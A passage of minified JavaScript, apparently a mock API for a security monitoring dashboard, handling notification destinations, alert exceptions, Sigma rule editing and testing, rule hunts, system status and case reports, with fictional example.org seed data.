n?.lastSeenAt===null?Y=Y.filter(e=>e!==n):n&&(n.silentAfterSeconds=null),L({actor:M(),action:`device.delete`,target:t.name,details:{address:t.address,kind:t.kind}}),new y(null,{status:204})})]}var Zs=6e4,Qs=60*Zs,$s=24*Qs,ec=`whsec_${`bW9jaw`.repeat(7)}bQ==`,tc=e=>`01930f6e-8a4b-7c2d-9e1f-de57${e.toString(16).padStart(8,`0`)}`,nc={level:`high`,hours:null,cases:!1,summaryAt:null,summaryOf:`day`,timeZone:`America/Lima`},rc={enabled:!0,language:`es`,dashboardUrl:`https://ambar.example.org`,waiting:0,lastSentAt:null,proven:!1,failingSince:null,error:null,nextAttemptAt:null};function ic(e=Date.now()){let t=t=>new Date(e-t).toISOString(),n={createdAt:t(30*$s),updatedAt:t(30*$s)},r=(e,n,r)=>({id:tc(e),title:n,createdAt:t(r+1e4),sentAt:t(r)}),i=[{...rc,...n,id:tc(1),kind:`slack`,name:`Security channel`,settings:{},host:`hooks.slack.com`,rules:{...nc,cases:!0},lastSentAt:t(12*Zs),proven:!0},{...rc,...n,id:tc(2),kind:`telegram`,name:`On call`,settings:{chatId:`-1001234567890`},host:`api.telegram.org`,rules:{...nc,level:`critical`},lastSentAt:t(9*Qs),proven:!0},{...rc,...n,id:tc(3),kind:`email`,name:`IT manager`,settings:{host:`smtp.example.org`,port:587,security:`starttls`,username:`ambar@example.org`,from:`ambar@example.org`,to:[`it.manager@example.org`]},host:`smtp.example.org`,rules:{...nc,level:null,summaryAt:`08:00`},lastSentAt:t(6*Qs),proven:!0},{...rc,...n,id:tc(4),kind:`webhook`,name:`Tickets`,settings:{},host:`tickets.example.org`,rules:{...nc,level:`medium`,hours:{days:[1,2,3,4,5],from:`09:00`,to:`18:00`,outside:`critical`}},waiting:3,lastSentAt:t(2*Qs),proven:!0,failingSince:t(50*Zs),error:{code:`failing`,status:503,at:t(4*Zs)},nextAttemptAt:t(-16*Zs)}],[a,o,s,c]=i.map(({id:e})=>e);return{destinations:i,messages:[[a??``,[r(11,`Alerta alta en web-02`,12*Zs),r(12,`admin dejó a ana.torres a cargo del caso 2`,3*Qs),r(13,`5 alertas nuevas, 1 de ellas crítica`,9*Qs)]],[o??``,[r(21,`Alerta crítica en bastion-01`,9*Qs)]],[s??``,[r(31,`Las últimas 24 horas`,6*Qs)]],[c??``,[{...r(41,`2 alertas nuevas`,50*Zs),sentAt:null},r(42,`Alerta media en web-01`,2*Qs)]]]}}var ac,oc=0,sc=1e3;function Q(){if(ac===void 0){let{destinations:e,messages:t}=ic();ac={destinations:e,messages:new Map(t)}}return ac}var cc=()=>Q().destinations,lc=(e,t,n)=>L({actor:M(),action:e,target:t,details:n}),uc=e=>T(409,`Conflict`,`The destination cannot be so`,[{path:e,message:e}]),dc=(e,t)=>Q().destinations.some(n=>n.id!==t&&n.name.toLowerCase()===e.toLowerCase());function fc(e){let t=_.safeParse(e);return t.success?Q().destinations.find(({id:e})=>e===t.data.id)??T(404,`Not Found`,`Destination not found`):E(t.error)}function pc(e){let{destinations:t}=Q(),n=t.filter(({id:t})=>t!==e.id);Q().destinations=[...n,e].toSorted((e,t)=>e.name.localeCompare(t.name))}var mc=(e,t,n)=>`host`in t?String(t.host):e===`telegram`?`api.telegram.org`:`url`in n?new URL(String(n.url)).host:``;function hc(){return[v.get(`/api/destinations`,()=>j()?y.json({items:Q().destinations,unreadable:oc}):T(401,`Unauthorized`,`Sign in to continue`)),v.post(`/api/destinations`,async({request:e})=>{let t=Ft.safeParse(await O(e));if(!t.success)return E(t.error);let{credentials:n,...r}=t.data;if(Q().destinations.length>=20)return uc(`too-many`);if(dc(r.name))return uc(`name-taken`);sc+=1;let i=new Date().toISOString(),a={...rc,...r,id:tc(sc),host:mc(r.kind,r.settings,n),createdAt:i,updatedAt:i};pc(a),lc(`destination.create`,a.id,{kind:r.kind,name:r.name});let o=r.kind===`webhook`?ec:null;return y.json({destination:a,signingSecret:o},{status:201})}),v.patch(`/api/destinations/:id`,async({params:e,request:t})=>{let n=fc(e);if(n instanceof y)return n;let r=m.safeParse(await O(t));if(!r.success)return E(r.error);let{credentials:i,...a}=r.data;if(a.kind!==n.kind)return uc(`other-kind`);if(a.name!==void 0&&dc(a.name,n.id))return uc(`name-taken`);let o=a.settings??n.settings,s={...n,...Object.fromEntries(Object.entries(a).filter(([,e])=>e!==void 0)),settings:o,host:mc(n.kind,o,i??{})||n.host,proven:n.proven&&i===void 0&&o===n.settings,failingSince:null,error:null,nextAttemptAt:null,updatedAt:new Date().toISOString()};return pc(s.enabled?s:{...s,waiting:0}),lc(`destination.update`,n.id,{kind:n.kind,name:s.name}),y.json({destination:s,signingSecret:null})}),v.delete(`/api/destinations/:id`,({params:e})=>{let t=fc(e);return t instanceof y?t:(Q().destinations=Q().destinations.filter(({id:e})=>e!==t.id),lc(`destination.delete`,t.id,{kind:t.kind,name:t.name}),new y(null,{status:204}))}),v.post(`/api/destinations/:id/test`,({params:e})=>{let t=fc(e);if(t instanceof y)return t;let n=t.error;return pc(n===null?{...t,proven:!0,failingSince:null,error:null,nextAttemptAt:null}:{...t,failingSince:t.failingSince??new Date().toISOString(),error:n}),lc(`destination.test`,t.id,{name:t.name,ok:n===null}),y.json({ok:n===null,error:n})}),v.get(`/api/destinations/:id/messages`,({params:e})=>{let t=fc(e);if(t instanceof y)return t;let n=Q().messages.get(t.id)??[];return y.json({items:n})})]}var gc=6e4,_c=1440*gc,vc=1e9,yc={free:171*vc,total:250*vc,daysLeft:null},bc=null,xc=yc,Sc=!0,Cc=[`unreachable`,`busy`,`failing`];function wc(){let e=Ks().filter(({status:e})=>e===`silent`).length,t=Io().filter(({status:e})=>e===`failing`),n=cc().filter(e=>e.enabled&&e.failingSince!==null&&!(e.proven&&Cc.includes(e.error?.code??``)));return[...e>0?[{code:`hosts_silent`,hosts:e}]:[],...t.length>0?[{code:`connectors_failing`,names:t.map(({name:e})=>e)}]:[],...n.length>0?[{code:`notices_stuck`,names:n.map(({name:e})=>e)}]:[]]}function Tc(e){return Array.from({length:30},(t,n)=>{let r=29-n;return{day:new Date(e-r*_c).toISOString().slice(0,10),bytes:Math.round((4.9-r*.094+.02*Math.sin(n))*vc)}})}function Ec(e){let t=Date.now(),n=10*gc,r=t-1440*gc,i=new Map;for(let{ts:a}of e.events){let e=Date.parse(a);if(e<=r||e>t)continue;let o=Math.floor(e/n)*n;i.set(o,(i.get(o)??0)+1)}let a=[...i.values()].reduce((e,t)=>e+t,0);return{at:new Date(t).toISOString(),version:`0.4.1`,startedAt:new Date(t-12*_c-300*gc).toISOString(),problems:[...bc??wc()],ingest:{perMinute:a/1440,events:a,rejected:3,lastAt:new Date(t-gc).toISOString()},detection:{rules:e.rules.filter(({enabled:e})=>e).length,delayMs:14200,windowMs:1e4,busy:.03,waiting:4},database:{bytes:4.9*vc,perDay:94e6,keepDays:90,keepBytes:null},disk:xc,copy:Sc?{at:new Date(t-300*gc).toISOString(),events:172e5,bytes:.31*vc}:null,memory:312e6,hours:[...i].sort(([e],[t])=>e-t).map(([e,t],n)=>({at:new Date(e).toISOString(),events:t,delayMs:11e3+n*1700%4300})),days:Tc(t),steps:{host:!0,notices:cc().some(({enabled:e,proven:t})=>e&&t),noticesAdded:cc().some(({enabled:e})=>e),retention:!0,people:Si().length>1}}}function Dc(e){return[v.get(`/api/status`,()=>y.json(Ec(e())))]}var Oc=864e5,$=e=>new Date(Date.now()+e*Oc).toISOString(),kc=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,Ac=`b7b1255e-2d9d-4c62-ae0f-b373fd8a9212`,jc,Mc=10,Nc=()=>[{id:kc(1),ruleId:null,ruleTitle:null,conditions:[{field:`source.ip`,kind:`network`,values:[`10.20.0.0/28`]}],reason:`Escáner de vulnerabilidades de la oficina: corre cada lunes.`,createdBy:k,createdAt:$(-27),until:$(3),state:`active`,endedBy:null,endedAt:null,leftOut:1204,lastLeftOut:$(-.2)},{id:kc(2),ruleId:Ac,ruleTitle:null,conditions:[{field:`user.name`,kind:`is`,values:[`practicante`]},{field:`sudo.command`,kind:`starts`,values:[`/usr/bin/apt `]}],reason:`Prácticas de administración de sistemas, hasta que acabe el ciclo.`,createdBy:k,createdAt:$(-10),until:$(80),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null},{id:kc(3),ruleId:Ac,ruleTitle:null,conditions:[{field:`host.name`,kind:`is`,values:[`db-01`,`db-02`]}],reason:Zr(`Mudanza de las bases de datos.`,w.img),createdBy:`ana`,createdAt:$(-60),until:$(30),state:`ended`,endedBy:k,endedAt:$(-20),leftOut:1,lastLeftOut:$(-21)}],Pc=()=>jc??=Nc(),Fc=e=>e.split(`.`).reduce((e,t)=>e*256+Number(t),0);function Ic(e,t){let[n=``,r=`32`]=t.split(`/`),i=2**(32-Number(r));return Math.floor(Fc(e)/i)===Math.floor(Fc(n)/i)}function Lc({field:e,kind:t,values:n},r){let i=r.get(e.toLowerCase());return i!==void 0&&n.some(e=>{let n=e.toLowerCase();switch(t){case`is`:return i===n;case`starts`:return i.startsWith(n);case`ends`:return i.endsWith(n);case`contains`:return i.includes(n);case`network`:return Ic(i,n)}})}function Rc(e,t){if(t.ruleType===`correlation`){let e=(t.groupKey??``).split(`,`).map(e=>e.split(`=`));return[new Map(e.map(([e=``,t=``])=>[e,t.toLowerCase()]))]}let n=new Set(e.alertEvents.get(t.id));return e.events.filter(e=>n.has(e.id)).map(({fields:e,host:t,user:n,srcIp:r})=>new Map(Object.entries({"host.name":t,"user.name":n,"source.ip":r,...e}).map(([e,t])=>[e.toLowerCase(),String(t).toLowerCase()])))}function zc(e,{ruleId:t,conditions:n,alertId:r}){let i=e.alerts.filter(e=>e.ruleType!==`system`&&(t===null||e.ruleId===t)&&e.lastSeen>=$(-30)),a=t=>Rc(e,t).length,o=i.filter(t=>{let r=Rc(e,t);return r.length>0&&r.every(e=>n.every(t=>Lc(t,e)))}),s=e=>e.ruleType===`correlation`||e.count<=a(e),c=o.filter(s),l=o.filter(e=>!s(e)),u=i.find(e=>e.id===r&&e.status!==`closed`),d=o.filter(e=>e.status!==`closed`&&(e===u||s(e)));return{reach:{alerts:i.length,looked:i.length,covered:c.length,partly:{alerts:l.length,events:l.reduce((e,{count:t})=>e+t,0),kept:l.reduce((e,t)=>e+a(t),0)},own:u===void 0?null:o.includes(u),open:d.length},open:d}}function Bc(e,t){let n=new Map;for(let r of e)n.set(t(r),[...n.get(t(r))??[],r]);return n}function Vc(e,t){let n=e.alerts.filter(e=>e.ruleType!==`system`&&e.lastSeen>=$(-t)),r=[...Bc(n,e=>e.ruleId)].filter(([,e])=>e.length>1).map(([t,n])=>{let r=e.rules.find(e=>e.id===t),i=Pc().filter(e=>e.ruleId===t&&e.state===`active`),a=[`host`,`user`,`ip`].flatMap(e=>{let[t]=[...Bc(n.flatMap(t=>t.entities[`${e}s`]),e=>e)].map(([e,t])=>[e,t.length]).sort((e,t)=>t[1]-e[1]);return t&&t[1]*2>n.length?[{what:e,value:t[0],alerts:t[1]}]:[]}),o=n.filter(e=>e.status===`closed`);return{id:t,title:n[0]?.ruleTitle??``,type:n[0]?.ruleType===`correlation`?`correlation`:`sigma`,level:r?.level??null,enabled:r?.enabled??!1,alerts:n.length,matches:n.reduce((e,t)=>e+t.count,0),closed:o.length,harmless:o.filter(e=>e.resolution!==`true_positive`).length,often:a.sort((e,t)=>t.alerts-e.alerts),exceptions:i.length,leftOut:i.reduce((e,t)=>e+t.leftOut,0)}});return r.sort((e,t)=>t.alerts-e.alerts||t.matches-e.matches||(e.id<t.id?-1:1)),{days:t,from:$(-t),alerts:n.length,rules:r.slice(0,10)}}function Hc(e){let t=t=>e().rules.find(e=>e.id===t)?.title??null,n=e=>({...e,ruleTitle:t(e.ruleId)}),r=e=>{let t=_.safeParse(e);return Pc().find(e=>e.id===t.data?.id)},i=()=>T(404,`Not Found`,`Exception not found`);return[v.get(`/api/exceptions`,({request:e})=>{let t=Ot.safeParse(D(e));if(!t.success)return E(t.error);let{ruleId:r,state:i}=t.data,a=Pc().filter(e=>e.state===`active`==(i===`active`)).filter(e=>r===void 0||e.ruleId===null||e.ruleId===r).sort((e,t)=>e.until<t.until?-1:1);return y.json({items:a.map(n)})}),v.post(`/api/exceptions/reach`,async({request:t})=>{let n=Et.safeParse(await O(t));return n.success?y.json(zc(e(),n.data).reach):E(n.error)}),v.post(`/api/exceptions`,async({request:r})=>{let i=Ct.safeParse(await O(r));if(!i.success)return E(i.error);let{ruleId:a,conditions:o,reason:s,days:c,closeOpen:l}=i.data,u=l?zc(e(),i.data).open:[];for(let e of u)e.status=`closed`,e.resolution=`false_positive`,e.note??=s;let d={id:kc(Mc+=1),ruleId:a,ruleTitle:null,conditions:o,reason:s,createdBy:M(),createdAt:$(0),until:$(c),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null};return Pc().push(d),L({actor:M(),action:`exception.create`,target:d.id,details:{rule:t(a),reason:s,until:d.until}}),y.json({exception:n(d),closed:u.length},{status:201})}),v.patch(`/api/exceptions/:id`,async({params:e,request:t})=>{let a=gt.safeParse(await O(t));if(!a.success)return E(a.error);let o=r(e);return o?o.state===`ended`?T(409,`Conflict`,`This exception was ended`):(o.reason=a.data.reason??o.reason,a.data.days!==void 0&&(o.until=$(a.data.days),o.state=`active`),y.json(n(o))):i()}),v.post(`/api/exceptions/:id/end`,({params:e})=>{let t=r(e);return t?(t.state!==`ended`&&(t.state=`ended`,t.endedBy=M(),t.endedAt=$(0)),y.json(n(t))):i()}),v.get(`/api/noise`,({request:t})=>{let n=qe.safeParse(D(t));return n.success?y.json(Vc(e(),n.data.days)):E(n.error)})]}var Uc=new Map;function Wc(e){let t=Uc.get(e),[n]=t??[],r=t?.at(-1);return n===void 0||r===void 0||n.source===null?null:{version:n.version,createdBy:r.writtenBy,createdAt:r.writtenAt,changedBy:n.writtenBy,changedAt:n.writtenAt}}var Gc=/^([a-z_-]+):\s*(.*)$/i,Kc=new Set([`title`,`id`,`name`,`related`,`status`,`description`,`references`,`author`,`date`,`modified`,`tags`,`logsource`,`detection`,`correlation`,`falsepositives`,`level`,`license`]),qc=e=>e.trim().replace(/^(['"])(.*)\1$/,`$2`);function Jc(e){let t={tops:new Map,under:new Map,selections:new Map,condition:null},n=``;for(let[r,i]of e.split(`
`).entries()){let e=r+1;if(/^\s*(#.*)?$/.test(i))continue;let[,a,o=``]=Gc.exec(i)??[];a===void 0?t.under.set(n,[...t.under.get(n)??[],{text:i,line:e}]):(n=a,t.tops.set(a,{value:qc(o),line:e}))}let r=[];for(let{text:e,line:n}of t.under.get(`detection`)??[]){let[,i=``,a=``]=/^\s*([^:]+?):(?:\s+(.*))?$/.exec(e)??[];/^\s*- /.test(e)?r.at(-1)?.values.push(qc(e.replace(/^\s*- /,``))):i===`condition`?t.condition={text:a,line:n}:/^\s{4}\S/.test(e)?t.selections.set(i,r=[]):r.push({key:i,values:a===``?[]:[qc(a)]})}return t}var Yc=e=>e.split(/[\s()]+/).filter(e=>!/^(and|or|not|of|them|all|\d*)$/i.test(e));function Xc(e,t,n){let r=[],i=(e,t,n={})=>r.push({severity:e,code:t,detail:null,suggestion:null,line:null,...n}),{tops:a,selections:o,condition:s}=e;for(let[e,{line:t}]of a)Kc.has(e)||i(`warning`,`key`,{detail:e,line:t});let c=a.has(`correlation`),l=c?[]:[`logsource`,`detection`];for(let t of[`title`,`id`,...l,`level`]){let n=a.get(t);(n===void 0||n.value===``&&!e.under.has(t))&&i(`error`,`missing`,{detail:t,line:n?.line??null})}let u=a.get(`level`);if(u?.value&&!bt.safeParse(u.value).success){let e=De.find(e=>e[0]===u.value[0])??null;i(`error`,`level`,{detail:u.value,suggestion:e,line:u.line})}let d=a.get(`id`);if(d?.value){let{value:e,line:r}=d,a=n.find(n=>n.id===e&&n.id!==t);t!==void 0&&e!==t?i(`error`,`id-changed`,{detail:t,line:r}):a&&i(`error`,`id-taken`,{detail:a.title,line:r})}if(!c&&a.has(`detection`)){s===null&&i(`error`,`missing`,{detail:`condition`});for(let e of Yc(s?.text??``))e.includes(`*`)||o.has(e)||i(`error`,`condition-name`,{detail:e,line:s?.line??null})}return r.sort((e,t)=>(e.line??1/0)-(t.line??1/0))}function Zc(e,{attack:t}){let n=t=>e.tops.get(t)?.value||null,r=t=>(e.under.get(t)??[]).map(({text:e})=>qc(e.replace(/^\s*- /,``))),i=Object.fromEntries((e.under.get(`logsource`)??[]).map(({text:e})=>e.split(`:`).map(e=>e.trim()))),a=Oe(r(`tags`)),o=n(`id`)??``,s=r(`references`).find(e=>e.startsWith(`https://github.com/SigmaHQ/`));return{id:o,name:n(`name`),title:n(`title`)??``,description:n(`description`),type:e.tops.has(`correlation`)?`correlation`:`sigma`,level:bt.catch(`medium`).parse(n(`level`)),status:`experimental`,author:n(`author`),references:r(`references`),date:n(`date`),modified:n(`modified`),tags:r(`tags`),techniques:a,tactics:t.tacticsFor(a),logsource:e.tops.has(`correlation`)?null:i,falsepositives:r(`falsepositives`),origin:`own`,path:`rules/own/${o}.yml`,url:s??null,license:s===void 0?null:`DRL-1.1`,supported:!0,unsupportedReason:null,buildingBlock:!1,enabled:!1}}var Qc=(e,t)=>t.logsources.some(t=>[`product`,`category`,`service`].every(n=>e.logsource?.[n]===void 0||e.logsource[n]===t[n]));function $c(e,t,n){let r=Jc(t),i=Xc(r,n,e.rules),a=Zc(r,e),o=e.events.filter(e=>Qc(a,e)).slice(0,50),s=new Set(o.flatMap(({fields:e})=>Object.keys(e))),c=fa(a)||a.type===`sigma`&&o.length===0,l=(r.under.get(`correlation`)??[]).map(({text:e})=>qc(e.replace(/^\s*- /,``))),{product:u}=a.logsource??{},d=u===`windows`?`windows_sysmon`:`linux_logs`;return{problems:i,rule:i.some(({severity:e})=>e===`error`)?null:a,logs:a.type===`sigma`?{arrive:!c,feeds:c?[d]:[]}:null,silences:e.rules.filter(e=>l.includes(e.id)||e.name&&l.includes(e.name)).map(({id:e,title:t})=>({id:e,title:t})),fields:[...s].sort()}}function el(e,{key:t,values:n}){let r=e.toLowerCase();return n.some(e=>{let n=e.toLowerCase();return t.includes(`|contains`)?r.includes(n):t.includes(`|startswith`)?r.startsWith(n):t.includes(`|endswith`)?r.endsWith(n):r===n})}function tl(e,t,n){let r=new Map(Object.entries(n.fields).map(([e,t])=>[e.toLowerCase(),String(t)])),i=[...e.selections].map(([t,n])=>{let i=n.map(e=>{let t=r.get((e.key.split(`|`)[0]??``).toLowerCase())??null;return{key:e.key,matched:t!==null&&el(t,e),said:t}}),a=RegExp(`\\bnot\\s+(\\d+ of )?${t}\\b`).test(e.condition?.text??``);return{name:t,matched:i.every(({matched:e})=>e),leavesOut:a,items:i}}),a=!Qc(t,n);return{event:n,matched:!a&&i.every(e=>e.matched!==e.leavesOut),otherLogs:a,parts:a?[]:i}}function nl(e,t,n){let r=e.events.map(e=>tl(t,n,e)).filter(({otherLogs:e})=>!e),i=r.filter(({matched:e})=>e),a=({parts:e})=>e.flatMap(({items:e})=>e).filter(({matched:e})=>e).length,[o]=r.toSorted((e,t)=>a(t)-a(e)),s=o===void 0?[]:[o];return{hours:168,matched:i.length,times:i.slice(0,5).map(({event:e})=>e.ts),examples:i.length>0?i.slice(0,5):s}}var rl={en:[`Say in a few words what it detects`,`What it looks for and why it matters`],es:[`Di en pocas palabras qué detecta`,`Qué busca y por qué importa`]};function il(e,t={product:`linux`,service:`sshd`},n=[[`event.outcome`,`failure`]]){let[r,i]=rl[e];return[`# ${r}`,`title: `,`id: ${Zt()}`,`status: experimental`,`# ${i}`,`description: `,`author: ${M()}`,`date: ${new Date().toISOString().slice(0,10)}`,`logsource:`,...Object.entries(t).map(([e,t])=>`    ${e}: ${String(t)}`),`detection:`,`    selection:`,...n.map(([e,t])=>`        ${e}: '${String(t).replaceAll(`'`,`''`)}'`),`    condition: selection`,`level: medium`,``].join(`
`)}var al=(e,{id:t,title:n,url:r})=>e.replace(/^title:.*$/m,`title: ${n} (copy)`).replace(/^id:.*$/m,`id: ${Zt()}\nrelated:\n    - id: ${t}\n      type: derived`).replace(/^references:$/m,r===null?`references:`:`license: DRL-1.1\nreferences:\n    - ${r}`),ol=(e,t)=>T(409,`Conflict`,`The rule was not changed`,t.map(t=>({path:e,message:t})));function sl(e,t,n,r){let i=Zc(Jc(t),e),a=Uc.get(i.id)??[],o=e.rules.find(({id:e})=>e===i.id),s={...i,enabled:o?.enabled??!1};e.rules=[...e.rules.filter(({id:e})=>e!==s.id),s].sort(ti),e.ruleSources.set(s.id,t);let c=(a[0]?.version??0)+1;return Uc.set(s.id,[{version:c,source:t,writtenBy:n,writtenAt:r},...a]),s}function cl(e,t,{by:n=M(),at:r=new Date().toISOString()}={}){return sl(e,t,n,r)}function ll(e){let n=({id:t,name:n})=>{let r=e();return r.rules.filter(e=>e.origin===`own`&&e.type===`correlation`&&e.id!==t).filter(e=>{let i=r.ruleSources.get(e.id)??``;return i.includes(t)||n!==null&&i.includes(n)}).map(({title:e})=>e)},r=({problems:e})=>e.filter(({severity:e})=>e===`error`).map(({code:e,detail:t})=>({path:`source`,message:`${e} (${t??``})`}));function i(t,n){let r=g.safeParse(t);if(!r.success)return E(r.error);let i=e().rules.find(({id:e})=>e===r.data.id);if(!i)return T(404,`Not Found`,`Rule not found`);let a=Wc(i.id);return a===null?ol(`not-own`,[`not one of the dashboard`]):n(i,a)}let a=(e,t)=>L({actor:M(),action:e,target:t.id,details:{title:t.title}});return[v.get(`/api/rules/new`,({request:t})=>{let n=Be.safeParse(D(t));if(!n.success)return E(n.error);let{from:r,event:i,language:a}=n.data,o=e();if(r!==void 0){let e=o.rules.find(({id:e})=>e===r),t=o.ruleSources.get(r);return!e||t===void 0?T(404,`Not Found`,`Rule not found`):y.json({source:al(t,e)})}if(i===void 0)return y.json({source:il(a)});let s=o.events.find(({id:e})=>e===i);if(!s)return T(404,`Not Found`,`Event not found`);let c=Object.entries(s.fields).filter(([,e])=>e!==null);return y.json({source:il(a,s.logsources[0],c.slice(0,3))})}),v.post(`/api/rules/check`,async({request:t})=>{let n=Le.safeParse(await O(t));return n.success?y.json($c(e(),n.data.source,n.data.id)):E(n.error)}),v.post(`/api/rules/try`,async({request:n})=>{let i=t.safeParse(await O(n));if(!i.success)return E(i.error);let a=e(),{source:o,id:s,with:c}=i.data,l=r($c(a,o,s));if(l.some(({message:e})=>e!==`missing (title)`))return T(400,`Bad Request`,`The rule cannot run`,l);let u=Jc(o),d=Zc(u,a);if(c.kind===`recent`)return y.json(nl(a,u,d));if(c.kind===`line`)return T(400,`Bad Request`,`The line cannot be read`,[{path:`with.text`,message:`not a syslog line`}]);let f=a.events.find(e=>e.id===c.id);if(!f)return T(404,`Not Found`,`Event not found`);let p=tl(u,d,f),m=+!!p.matched;return y.json({hours:null,matched:m,times:[],examples:[p]})}),v.post(`/api/rules`,async({request:t})=>{let n=se.safeParse(await O(t));if(!n.success)return E(n.error);let i=r($c(e(),n.data.source));if(i.length>0)return T(400,`Bad Request`,`The rule cannot run`,i);let o=cl(e(),n.data.source);return a(`rule.create`,o),y.json(o,{status:201})}),v.put(`/api/rules/:id`,async({params:t,request:n})=>{let o=xt.safeParse(await O(n));if(!o.success)return E(o.error);let{source:s,version:c}=o.data;return i(t,(t,n)=>{if(n.version!==c)return ol(`changed`,[`somebody changed it`]);let i=r($c(e(),s,t.id));if(i.length>0)return T(400,`Bad Request`,`The rule cannot run`,i);if(s===e().ruleSources.get(t.id))return y.json(t);let o=cl(e(),s);return a(`rule.edit`,o),y.json(o)})}),v.delete(`/api/rules/:id`,({params:t})=>i(t,(t,r)=>{let i=n(t);if(i.length>0)return ol(`breaks`,i);let o=e();o.rules=o.rules.filter(({id:e})=>e!==t.id),o.ruleSources.delete(t.id);let s=new Date().toISOString(),c={version:r.version+1,source:null,writtenBy:M()};return Uc.set(t.id,[{...c,writtenAt:s},...Uc.get(t.id)??[]]),a(`rule.delete`,t),new y(null,{status:204})})),v.get(`/api/rules/:id/versions`,({params:e})=>i(e,e=>y.json({items:Uc.get(e.id)??[]})))]}var ul=new Map;function dl(e,t,n,r){let i=new Map(e.events.map(e=>[e.id,e])),a=e.alerts.filter(e=>e.ruleId===t.id),o=a.flatMap(({id:t})=>e.alertEvents.get(t)??[]).flatMap(e=>i.get(e)??[]).filter(({ts:e})=>e>=n.from&&Date.parse(e)<=r).sort((e,t)=>e.ts<t.ts?1:-1),s=new Map,c=Jt[n.bucket],l=n.utcOffset*6e4;for(let{ts:e}of o){let t=Math.floor((Date.parse(e)+l)/c)*c-l;s.set(t,(s.get(t)??0)+1)}let u=r>=Date.parse(n.to);return{...n,state:u?`done`:`running`,doneTo:new Date(r).toISOString(),events:o.length*3,matches:o.length,alerts:o.length===0?0:a.length,firstMatch:o.at(-1)?.ts??null,lastMatch:o[0]?.ts??null,overTime:[...s].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t})),found:o.slice(0,50).map(e=>({t:e.ts,silentSince:null,events:1,event:e})),endedAt:u?new Date().toISOString():null}}var fl=({from:e,to:t,utcOffset:n})=>({from:new Date(e).toISOString(),to:new Date(t).toISOString(),state:`running`,doneTo:new Date(e).toISOString(),events:0,matches:0,alerts:0,leftOut:0,firstMatch:null,lastMatch:null,bucket:Date.parse(t)-Date.parse(e)>3*Jt[`1d`]?`1d`:`1h`,utcOffset:n,overTime:[],found:[],startedBy:M(),startedAt:new Date().toISOString(),endedAt:null});function pl(e){function t(t){let n=g.safeParse(t);return n.success?e().rules.find(({id:e})=>e===n.data.id)??T(404,`Not Found`,`Rule not found`):E(n.error)}let r=e=>({hunt:ul.get(e.id)??null}),i=(e,{id:t,title:n})=>L({actor:M(),action:e,target:t,details:{title:n}});return[v.get(`/api/rules/:id/hunt`,({params:n})=>{let i=t(n);if(i instanceof y)return i;let a=ul.get(i.id);if(a?.state===`running`){let[t,n,r]=[a.from,a.to,a.doneTo].map(e=>Date.parse(e)),o=Math.min(n??0,(r??0)+((n??0)-(t??0))/4);ul.set(i.id,dl(e(),i,a,o))}return y.json(r(i))}),v.post(`/api/rules/:id/hunt`,async({params:e,request:a})=>{let o=t(e);if(o instanceof y)return o;let s=n.safeParse(await O(a));return s.success?o.supported?[...ul.values()].some(({state:e})=>e===`running`)?T(409,`Conflict`,`Another hunt is running`):(ul.set(o.id,fl(s.data)),i(`hunt.start`,o),y.json(r(o),{status:201})):T(409,`Conflict`,`The engine cannot run this rule`):E(s.error)}),v.post(`/api/rules/:id/hunt/stop`,({params:e})=>{let n=t(e);if(n instanceof y)return n;let a=ul.get(n.id);return a?.state===`running`&&(ul.set(n.id,{...a,state:`stopped`,endedAt:new Date().toISOString()}),i(`hunt.stop`,n)),y.json(r(n))})]}async function ml(e,t){let n=new URL(`/api/rules/${e}/playbook?lang=${t}`,window.location.origin),r=await window.fetch(n);return r.ok?Lt.parse(await r.json()).playbook:null}var hl=864e5;async function gl(e,t){let n=await ml(e,t);return n&&{text:n.summary,byAi:!0}}var _l=e=>{let t=new Map;for(let n of e)t.set(n.ruleId,[...t.get(n.ruleId)??[],n]);return[...t.values()].toSorted((e,t)=>vl(t)-vl(e)||t.length-e.length)},vl=e=>Math.max(...e.map(({level:e})=>qt(e))),yl=e=>De[vl(e)-1]??`informational`;function bl(e,t){let n=new Set(t.flatMap(({id:t})=>e.alertEvents.get(t)??[]));return e.events.filter(({id:e})=>n.has(e)).toSorted((e,t)=>Date.parse(e.ts)-Date.parse(t.ts))}var xl=e=>e.map(e=>`${JSON.stringify({...e,streamId:null})}\n`).join(``);async function Sl(e){let t=new TextEncoder().encode(xl(e)),n=[...new Uint8Array(await crypto.subtle.digest(`SHA-256`,t))].map(e=>e.toString(16).padStart(2,`0`)).join(``);return{events:e.length,bytes:t.length,sha256:n,missing:0}}async function Cl(e,t,n){let r=wo(e,t);if(r===void 0)return;let{alerts:i,entries:a}=r,o=_l(i),c=await Promise.all(o.slice(0,20).map(async t=>{let[r]=t;if(r===void 0)return[];let i=bl(e,t);return[{ruleId:r.ruleId,title:s(n,{ruleId:r.ruleId,title:r.ruleTitle}),level:yl(t),alerts:t.length,matches:t.reduce((e,{count:t})=>e+t,0),kept:i.length,firstSeen:t.map(({firstSeen:e})=>e).toSorted()[0]??r.firstSeen,lastSeen:t.map(({lastSeen:e})=>e).toSorted().at(-1)??r.lastSeen,hosts:[...new Set(t.flatMap(({host:e})=>e??[]))],techniques:[...new Set(t.flatMap(({techniques:e})=>e))],tactics:[...new Set(t.flatMap(({tactics:e})=>e))],author:r.author,url:r.ruleUrl,license:r.license,explained:await gl(r.ruleId,n),events:i.filter((e,t)=>t<2||t===i.length-1)}]})),l=new Map;for(let t of i)for(let n of Va(e,t).about){let e=`${n.kind} ${n.name}`;l.set(e,{...n,alerts:(l.get(e)?.alerts??0)+1})}let u=e=>[...l.values()].filter(t=>t.kind===e);return{at:new Date().toISOString(),case:r.case,alerts:i,entries:a,detections:c.flat(),moreRules:Math.max(o.length-20,0),involved:{items:pt.flatMap(e=>u(e).toSorted((e,t)=>t.alerts-e.alerts).slice(0,12).map(({name:t,importance:n,owner:r,address:i,alerts:a})=>({kind:e,name:t,importance:n,owner:r,address:i,alerts:a}))),more:{host:0,user:0,address:0},countries:i.map(t=>Va(e,t).countries).find(Boolean)??null,threats:Ea(u(`address`).map(({name:e})=>e))},evidence:await Sl(bl(e,i))}}var wl=()=>({informational:0,low:0,medium:0,high:0,critical:0}),Tl=e=>{let t=wl();for(let{level:n}of e)t[n]+=1;return t},El=e=>Math.round(Date.parse(`${e}T00:00:00Z`)/hl/7);function Dl(e,t){let n=El(t);return 